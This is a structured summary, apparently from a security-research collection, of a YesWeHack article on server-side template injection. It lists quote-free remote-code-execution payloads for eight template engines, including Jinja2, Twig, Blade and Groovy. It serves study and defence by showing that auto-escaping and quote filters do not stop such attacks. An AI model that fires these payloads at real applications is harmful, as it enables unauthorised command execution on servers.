# YesWeHack: RCE everywhere (no-quote self-contained payloads, 8 engines)

- **Vuln type / sub-variant:** filter/auto-escape bypass; self-contained RCE without quotes or external params; across Jinja2, Mako, Twig, Smarty, Blade, Groovy, FreeMarker, Razor.
- **Target type:** apps with auto-escaping / strict quote filtering; double-rendering templates.
- **Recon signal:** `{{7*7}}`/`${7*7}` evaluates but quotes are stripped -> need quote-free string construction.
- **Root cause:** auto-escaping + quote filters do not stop native string-building built-ins (chr, lower_abc, char casting, blocks, array_map).
- **Exploitation steps (string-build then execute):**
  1. Jinja2: slice globals string `{{self.__init__.__globals__.__str__()[1786:1788]}}`="id"; RCE via `...cycler.__init__.__globals__.os.popen(...).read()`.
  2. Mako: `${str().join(chr(i)for(i)in[105,100])}`; RCE `self.module.cache.util.os.popen(...).read()`.
  3. Twig: `{%block U%}id000passthru{%endblock%}{%set x=block(_charset|first)|split(000)%}{{[x|first]|map(x|last)|join}}`.
  4. Smarty: `{chr(105)|cat:chr(100)}`; RCE `passthru(implode(...array_map(...)))`.
  5. Blade: `{{passthru(implode(null,array_map(chr(99).chr(104).chr(114),[105,100])))}}`.
  6. Groovy: `${x=new String();for(i in[105,100]){x+=((char)i).toString()};x.execute().text}`.
  7. FreeMarker: `?lower_abc` (1->a, 27->aa) char-building `?new()`.
  8. Razor: build string from int[] then `@System.Diagnostics.Process.Start(_PROGRAM_,_COMMAND_)`.
- **Bypasses used:** chr/ASCII char-building, FreeMarker `?lower_abc`/`?upper_abc`, Twig `_charset`+block+split+map, Groovy `/**/` for no-space.
- **Impact:** RCE on each engine, no quotes/plugins/external resources.
- **Bounty:** not stated (Ekoparty 2024 research).
- **Lesson / pattern:** auto-escaping + quote filters are NOT defense; engine internals reconstruct any string. Double-render adds the `_context`/`_charset` Twig variants.
- **Source:**
  - Title: Limitations are just an illusion: advanced SSTI with RCE everywhere
  - Author: Brumens (YesWeHack)
  - URL: https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
  - Date: 2025-03-24
  - Disclosed report: none
  - Raw file: `sources/ssti/06-yeswehack-rce-everywhere.md`
